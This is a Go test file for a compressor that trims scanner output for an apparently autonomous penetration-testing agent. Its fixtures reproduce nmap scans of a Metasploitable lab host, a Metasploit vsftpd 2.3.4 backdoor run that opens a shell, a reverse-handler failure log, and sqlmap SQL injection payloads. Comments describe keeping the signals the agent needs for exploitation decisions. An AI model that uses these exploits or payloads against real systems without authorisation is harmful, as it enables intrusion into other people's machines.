package tools

import (
	"strings"
	"testing"
)

// ── Representative workloads ──────────────────────────────────────────────────

// Real-world nmap -sV output for Metasploitable 2 (172.18.0.2).
// This is the kind of output the agent sees during the infrastructure workflow.
var nmapMetasploitable = "Starting Nmap 7.94 ( https://nmap.org ) at 2026-12-29 10:00 UTC\n" +
	"Nmap scan report for 172.18.0.2\n" +
	"Host is up (0.00074s latency).\n" +
	"Not shown: 985 closed tcp ports (reset)\n" +
	"PORT     STATE SERVICE     VERSION\n" +
	"21/tcp   open  ftp         vsftpd 2.3.4\n" +
	"22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)\n" +
	"| ssh-hostkey:\n" +
	"|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)\n" +
	"|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)\n" +
	"23/tcp   open  telnet      Linux telnetd\n" +
	"25/tcp   open  smtp        Postfix smtpd\n" +
	"|_smtp-commands: metasploitable.localdomain, PIPELINING, SIZE 10240000, VRFY, ETRN, STARTTLS, ENHANCEDSTATUSCODES, 8BITMIME, DSN\n" +
	"80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)\n" +
	"|_http-title: Metasploitable2 - Linux\n" +
	"|_http-server-header: Apache/2.2.8 (Ubuntu) DAV/2\n" +
	"111/tcp  open  rpcbind     2 (RPC #100000)\n" +
	"139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)\n" +
	"445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)\n" +
	"513/tcp  open  login\n" +
	"514/tcp  open  shell       Netkit rshd\n" +
	"2121/tcp open  ftp         ProFTPD 1.3.1\n" +
	"3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5\n" +
	"5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7\n" +
	"|_ssl-date: 2026-12-29T10:00:00+00:00; +0s from scanner time.\n" +
	"8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)\n" +
	"|_ajp-headers: HTTP_ACCEPT=*/*\n" +
	"8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1\n" +
	"|_http-title: Apache Tomcat/5.5\n" +
	"Service Info: Host: metasploitable.localdomain; OS: Linux; CPE: cpe:/o:linux:linux_kernel\n" +
	"OS details: Linux 2.6.17 - 2.6.36\n" +
	"Nmap done: 1 IP address (1 host up) scanned in 12.47 seconds\n" +
	strings.Repeat("Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .\n", 15)

// Real-world msfconsole output for vsftpd 2.3.4 backdoor exploitation.
var msfVsftpd = "msf6 > use exploit/unix/ftp/vsftpd_234_backdoor\n" +
	"[*] No payload configured, defaulting to cmd/unix/interact\n" +
	"msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 172.18.0.2\n" +
	"RHOSTS => 172.18.0.2\n" +
	"msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RPORT 21\n" +
	"RPORT => 21\n" +
	"msf6 exploit(unix/ftp/vsftpd_234_backdoor) > run\n\n" +
	"[*] 172.18.0.2:21 - Banner: 220 (vsFTPd 2.3.4)\n" +
	"[*] 172.18.0.2:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)\n" +
	"[*] 172.18.0.2:21 - This module exploits a malicious backdoor that was added to the\n" +
	"[*] VSFTPD download archive. This backdoor was introduced into the vsftpd-2.3.4.tar.gz\n" +
	"[*] archive between June 30th 2011 and July 1st 2011 according to the most recent\n" +
	"[*] information available. This backdoor was removed on July 3rd 2011.\n" +
	"[+] 172.18.0.2:21 - The target appears to be vulnerable.\n" +
	"[+] 172.18.0.2:21 - Backdoor has been spawned!\n" +
	"[*] Found shell.\n" +
	"[*] Command shell session 1 opened (10.0.2.100:43489 -> 172.18.0.2:6200) at 2026-12-29 10:01:33 +0000\n" +
	strings.Repeat("[*] Attempting to establish connection\n[*] Waiting for handler\n", 20)

// SQLMap output for a confirmed injection.
var sqlmapConfirmed = "        ___\n" +
	"       __H__\n" +
	" ___ ___[,]_____ ___ ___  {1.7.8#stable}\n" +
	"|_ -| . [,]     | .'| . |\n" +
	"|___|_  [']_|_|_|__,|  _|\n" +
	"      |_|V...       |_|   https://sqlmap.org\n\n" +
	"[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal.\n\n" +
	"[10:00:00] [INFO] testing connection to the target URL\n" +
	"[10:00:00] [INFO] checking if the target is protected by some kind of WAF/IPS\n" +
	"[10:00:01] [INFO] testing if the target URL content is stable\n" +
	"[10:00:01] [INFO] target URL content is stable\n" +
	"[10:00:01] [INFO] testing if GET parameter 'id' is dynamic\n" +
	"[10:00:01] [INFO] GET parameter 'id' appears to be dynamic\n" +
	"[10:00:02] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')\n" +
	"[10:00:02] [INFO] testing for SQL injection on GET parameter 'id'\n" +
	"[10:00:03] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'\n" +
	"[10:00:03] [INFO] GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable\n" +
	"GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N]\n" +
	"[10:00:05] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'\n" +
	"[10:00:06] [INFO] GET parameter 'id' appears to be 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)' injectable\n" +
	"[10:00:06] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'\n" +
	"[10:00:07] [INFO] target URL appears to have 2 columns in query\n" +
	"[10:00:07] [INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 2 columns' injectable\n" +
	"Parameter: id (GET)\n" +
	"    Type: boolean-based blind\n" +
	"    Title: AND boolean-based blind - WHERE or HAVING clause\n" +
	"    Payload: id=1 AND 2863=2863\n\n" +
	"    Type: time-based blind\n" +
	"    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)\n" +
	"    Payload: id=1 AND SLEEP(5)\n\n" +
	"    Type: UNION query\n" +
	"    Title: Generic UNION query (NULL) - 2 columns\n" +
	"    Payload: id=NULL UNION ALL SELECT NULL,CONCAT(0x71706a7671,0x4c4b4e4a6243536f71747547637a4f70666755546659594e73596f68557a4a7574756e,0x7170706271)-- -\n\n" +
	"web application technology: PHP 5.2.4, Apache 2.2.8\n" +
	"back-end DBMS: MySQL >= 5.0.12\n" +
	strings.Repeat("[10:00:08] [INFO] testing more heuristics and fuzzing payloads, please wait...\n", 20)

// Nuclei output with real findings.
var nucleiFindings = "[2026-12-29 10:00:01] [info] [tech-detect] [http] [info] http://172.18.0.3:3000 [express,angular,nodejs]\n" +
	"[2026-12-29 10:00:02] [info] [http-missing-security-headers] [http] [info] http://172.18.0.3:3000\n" +
	"[2026-12-29 10:00:03] [critical] [sqli-error-based] [http] [critical] http://172.18.0.3:3000/rest/products/search?q=' [SQLite error]\n" +
	"[2026-12-29 10:00:04] [high] [cors-misconfig] [http] [high] http://172.18.0.3:3000/api/Products [Access-Control-Allow-Origin: *]\n" +
	"[2026-12-29 10:00:05] [medium] [exposed-admin-panel] [http] [medium] http://172.18.0.3:3000/rest/admin/application-configuration\n" +
	strings.Repeat("[2026-12-29 10:00:06] [info] [template-loading] Loading templates from /root/nuclei-templates...\n", 30)

// ── Tests ─────────────────────────────────────────────────────────────────────

func TestCompress_NmapPreservesAllOpenPorts(t *testing.T) {
	stats := MeasureCompression("run_shell", nmapMetasploitable)
	out := compressToolOutput("run_shell", nmapMetasploitable)

	// Every open port must appear in the compressed output
	requiredPorts := []string{
		"21/tcp", "22/tcp", "23/tcp", "25/tcp", "80/tcp",
		"111/tcp", "139/tcp", "445/tcp", "513/tcp", "514/tcp",
		"2121/tcp", "3306/tcp", "5432/tcp", "8009/tcp", "8180/tcp",
	}
	for _, port := range requiredPorts {
		if !strings.Contains(out, port) {
			t.Errorf("compressed nmap output missing port %s", port)
		}
	}

	// Service versions must be retained (critical for exploitation decisions)
	requiredVersions := []string{
		"vsftpd 2.3.4",          // the exploitable version
		"OpenSSH 4.7p1",
		"Apache httpd 2.2.8",
		"MySQL 5.0.51a",
		"PostgreSQL DB 8.3.0",
		"Apache Tomcat",
		"ProFTPD 1.3.1",
	}
	for _, ver := range requiredVersions {
		if !strings.Contains(out, ver) {
			t.Errorf("compressed nmap output missing service version %q", ver)
		}
	}

	// NSE script results must be retained
	if !strings.Contains(out, "ssh-hostkey") {
		t.Error("compressed nmap output must retain NSE ssh-hostkey results")
	}
	if !strings.Contains(out, "smtp-commands") {
		t.Error("compressed nmap output must retain NSE smtp-commands results")
	}

	// OS and service info
	if !strings.Contains(out, "Linux") {
		t.Error("compressed nmap output must retain OS info")
	}
	if !strings.Contains(out, "Service Info") {
		t.Error("compressed nmap output must retain service info line")
	}

	// Host target
	if !strings.Contains(out, "172.18.0.2") {
		t.Error("compressed nmap output must retain target IP")
	}

	// Compression note
	if !strings.Contains(out, "spill file") {
		t.Error("compressed nmap output must reference spill file for raw output")
	}

	// Must actually compress
	if !stats.WasCompressed {
		t.Errorf("expected compression to trigger (orig=%d chars)", stats.OriginalChars)
	}
	if stats.TokensSaved <= 0 {
		t.Errorf("expected positive token savings, got %d", stats.TokensSaved)
	}

	t.Logf("Nmap compression: %d tokens → %d tokens, saved %d (%.0f%%)",
		stats.OriginalTokens, stats.CompressedTokens, stats.TokensSaved,
		100*float64(stats.TokensSaved)/float64(stats.OriginalTokens))
}

func TestCompress_NmapEnablesExploitationDecision(t *testing.T) {
	out := compressToolOutput("run_shell", nmapMetasploitable)

	// The agent needs vsftpd 2.3.4 on port 21 to decide to use the vsftpd backdoor exploit.
	// This is the critical exploitation decision signal.
	if !strings.Contains(out, "vsftpd 2.3.4") {
		t.Fatal("CRITICAL: vsftpd 2.3.4 missing from compressed output — agent cannot make exploitation decision")
	}
	if !strings.Contains(out, "21/tcp") {
		t.Fatal("CRITICAL: port 21 missing from compressed output — agent cannot target correct port")
	}

	// MySQL on 3306 → agent should consider MySQL exploitation
	if !strings.Contains(out, "3306") || !strings.Contains(out, "MySQL") {
		t.Error("compressed output must retain MySQL service for follow-up exploitation")
	}

	// PostgreSQL on 5432 → agent should consider PostgreSQL exploitation
	if !strings.Contains(out, "5432") || !strings.Contains(out, "PostgreSQL") {
		t.Error("compressed output must retain PostgreSQL service for follow-up exploitation")
	}
}

func TestCompress_MsfPreservesSessionAndEvidence(t *testing.T) {
	stats := MeasureCompression("run_shell", msfVsftpd)
	out := compressToolOutput("run_shell", msfVsftpd)

	// Session opened — highest priority evidence
	if !strings.Contains(out, "session") && !strings.Contains(out, "Session") {
		t.Fatal("CRITICAL: session open missing from compressed msf output")
	}
	if !strings.Contains(out, "172.18.0.2") {
		t.Fatal("CRITICAL: target IP missing from compressed msf output")
	}

	// Backdoor confirmation
	if !strings.Contains(out, "spawned") && !strings.Contains(out, "Backdoor") {
		t.Error("compressed msf output must retain backdoor confirmation")
	}

	// Vulnerability confirmation line
	if !strings.Contains(out, "vulnerable") {
		t.Error("compressed msf output must retain vulnerability confirmation")
	}

	// All [+] lines must be present (they are always high-priority)
	for _, line := range strings.Split(msfVsftpd, "\n") {
		if strings.HasPrefix(line, "[+]") {
			if !strings.Contains(out, strings.TrimSpace(line)) {
				t.Errorf("compressed msf output missing [+] line: %q", line)
			}
		}
	}

	if !stats.WasCompressed {
		t.Errorf("expected compression to trigger (orig=%d chars)", stats.OriginalChars)
	}
	t.Logf("Msf compression: %d tokens → %d tokens, saved %d (%.0f%%)",
		stats.OriginalTokens, stats.CompressedTokens, stats.TokensSaved,
		100*float64(stats.TokensSaved)/float64(stats.OriginalTokens))
}

func TestCompress_MsfPreservesAllErrors(t *testing.T) {
	failOutput := `msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on 0.0.0.0:4444
[-] 172.18.0.2:21 - Exploit failed: ECONNREFUSED - Connection refused on 172.18.0.2:21
[-] 172.18.0.2:21 - No session was created.
[*] Exploit completed, but no session was created.
` + strings.Repeat("[*] Trying to reconnect...\n[*] Waiting 5s before retry\n", 25)

	out := compressToolOutput("run_shell", failOutput)

	// Both error lines must survive
	if !strings.Contains(out, "Exploit failed") {
		t.Error("CRITICAL: exploit failure line missing from compressed output")
	}
	if !strings.Contains(out, "No session was created") {
		t.Error("CRITICAL: no-session line missing from compressed output")
	}
	// The connection error detail
	if !strings.Contains(out, "ECONNREFUSED") {
		t.Error("connection error detail must be retained for diagnosis")
	}
}

func TestCompress_SQLMapPreservesInjectionEvidence(t *testing.T) {
	stats := MeasureCompression("run_shell", sqlmapConfirmed)
	out := compressToolOutput("run_shell", sqlmapConfirmed)

	// Parameter name and injection type
	if !strings.Contains(out, "Parameter") || !strings.Contains(out, "id") {
		t.Fatal("CRITICAL: injection parameter missing from compressed sqlmap output")
	}
	// All three injection types
	for _, typ := range []string{"boolean-based blind", "time-based blind", "UNION query"} {
		if !strings.Contains(out, typ) {
			t.Errorf("injection type %q missing from compressed sqlmap output", typ)
		}
	}
	// Actual payloads — needed to understand the vulnerability
	if !strings.Contains(out, "Payload") {
		t.Error("payloads must be retained in compressed sqlmap output")
	}
	// DBMS identification
	if !strings.Contains(out, "MySQL") {
		t.Error("DBMS type must be retained in compressed sqlmap output")
	}
	// Web technology (useful for exploit chaining)
	if !strings.Contains(out, "PHP") {
		t.Error("web technology must be retained in compressed sqlmap output")
	}

	if !stats.WasCompressed {
		t.Errorf("expected compression to trigger (orig=%d chars)", stats.OriginalChars)
	}
	t.Logf("SQLMap compression: %d tokens → %d tokens, saved %d (%.0f%%)",
		stats.OriginalTokens, stats.CompressedTokens, stats.TokensSaved,
		100*float64(stats.TokensSaved)/float64(stats.OriginalTokens))
}

func TestCompress_NucleiPreservesAllFindings(t *testing.T) {
	stats := MeasureCompression("run_shell", nucleiFindings)
	out := compressToolOutput("run_shell", nucleiFindings)

	// Critical finding must be present
	if !strings.Contains(out, "critical") && !strings.Contains(out, "sqli-error-based") {
		t.Error("CRITICAL: critical SQLi finding missing from compressed nuclei output")
	}
	// High finding
	if !strings.Contains(out, "cors-misconfig") {
		t.Error("high-severity cors-misconfig finding missing from compressed nuclei output")
	}
	// Matched-at URL
	if !strings.Contains(out, "172.18.0.3") {
		t.Error("target URL must be retained in compressed nuclei output")
	}
	// Tech detection
	if !strings.Contains(out, "express") {
		t.Error("tech detection result must be retained")
	}

	if !stats.WasCompressed {
		t.Errorf("expected compression to trigger (orig=%d chars)", stats.OriginalChars)
	}
	t.Logf("Nuclei compression: %d tokens → %d tokens, saved %d (%.0f%%)",
		stats.OriginalTokens, stats.CompressedTokens, stats.TokensSaved,
		100*float64(stats.TokensSaved)/float64(stats.OriginalTokens))
}

func TestCompress_ShortOutputNeverCompressed(t *testing.T) {
	short := "21/tcp open ftp vsftpd 2.3.4\n22/tcp open ssh OpenSSH 4.7\n"
	out := compressToolOutput("run_shell", short)
	if out != short {
		t.Error("short output below threshold must never be compressed")
	}
	stats := MeasureCompression("run_shell", short)
	if stats.WasCompressed {
		t.Error("short output must not be flagged as compressed")
	}
}

func TestCompress_UnknownFormatUnchanged(t *testing.T) {
	// Generic long output with no scanner pattern
	generic := strings.Repeat("Random command output line that is not from any recognized scanner tool.\n", 60)
	out := compressToolOutput("run_shell", generic)
	if out != generic {
		t.Error("output from unknown scanner format must be returned unchanged")
	}
}

func TestCompress_NonShellToolUnchanged(t *testing.T) {
	long := strings.Repeat("output line\n", 200)
	out := compressToolOutput("http_request", long)
	if out != long {
		t.Error("non-shell tools must not be compressed")
	}
}

func TestCompress_NmapMultipleHosts(t *testing.T) {
	multi := nmapMetasploitable + `
Nmap scan report for 172.18.0.3
Host is up (0.00088s latency).
PORT     STATE SERVICE VERSION
3000/tcp open  http    Node.js Express framework
8080/tcp open  http    nginx 1.18.0
Nmap done: 2 IP addresses (2 hosts up) scanned in 15.00 seconds
` + strings.Repeat("Service detection performed.\n", 10)

	out := compressToolOutput("run_shell", multi)

	// Both hosts must appear
	if !strings.Contains(out, "172.18.0.2") {
		t.Error("first host missing from multi-host nmap compression")
	}
	if !strings.Contains(out, "172.18.0.3") {
		t.Error("second host missing from multi-host nmap compression")
	}
	if !strings.Contains(out, "3000/tcp") {
		t.Error("second host's port 3000 missing")
	}
	if !strings.Contains(out, "Express") {
		t.Error("second host's service missing")
	}
}

func TestCompress_TokenMeasurement(t *testing.T) {
	// Measure actual token savings across all workloads and report
	type measurement struct {
		name  string
		input string
	}
	workloads := []measurement{
		{"nmap-metasploitable", nmapMetasploitable},
		{"msf-vsftpd",          msfVsftpd},
		{"sqlmap-confirmed",    sqlmapConfirmed},
		{"nuclei-findings",     nucleiFindings},
	}

	totalOrigTokens := 0
	totalCompTokens := 0

	for _, w := range workloads {
		stats := MeasureCompression("run_shell", w.input)
		totalOrigTokens += stats.OriginalTokens
		totalCompTokens += stats.CompressedTokens

		pct := 0.0
		if stats.OriginalTokens > 0 {
			pct = 100 * float64(stats.TokensSaved) / float64(stats.OriginalTokens)
		}
		t.Logf("%-30s orig=%4d tokens  compressed=%4d tokens  saved=%4d (%.0f%%)",
			w.name, stats.OriginalTokens, stats.CompressedTokens, stats.TokensSaved, pct)

		if stats.WasCompressed && stats.TokensSaved < 0 {
			t.Errorf("%s: compression made output LARGER (saved=%d)", w.name, stats.TokensSaved)
		}
	}

	totalSaved := totalOrigTokens - totalCompTokens
	overallPct := 0.0
	if totalOrigTokens > 0 {
		overallPct = 100 * float64(totalSaved) / float64(totalOrigTokens)
	}
	t.Logf("TOTAL: orig=%d tokens  compressed=%d tokens  saved=%d (%.0f%%)",
		totalOrigTokens, totalCompTokens, totalSaved, overallPct)

	// Require meaningful reduction on the full workload
	if overallPct < 20 {
		t.Errorf("expected at least 20%% token reduction across workloads, got %.1f%%", overallPct)
	}
}

func TestCompress_NmapDoneLineRetained(t *testing.T) {
	out := compressToolOutput("run_shell", nmapMetasploitable)
	if !strings.Contains(out, "Nmap done") {
		t.Error("Nmap done line must be retained (contains host count and timing)")
	}
}

func TestCompress_MsfSessionConnectionDetailsRetained(t *testing.T) {
	out := compressToolOutput("run_shell", msfVsftpd)
	// Connection tuple e.g. 10.0.2.100:43489 -> 172.18.0.2:6200
	if !strings.Contains(out, "6200") {
		t.Error("session port 6200 must be retained for post-exploitation reference")
	}
}
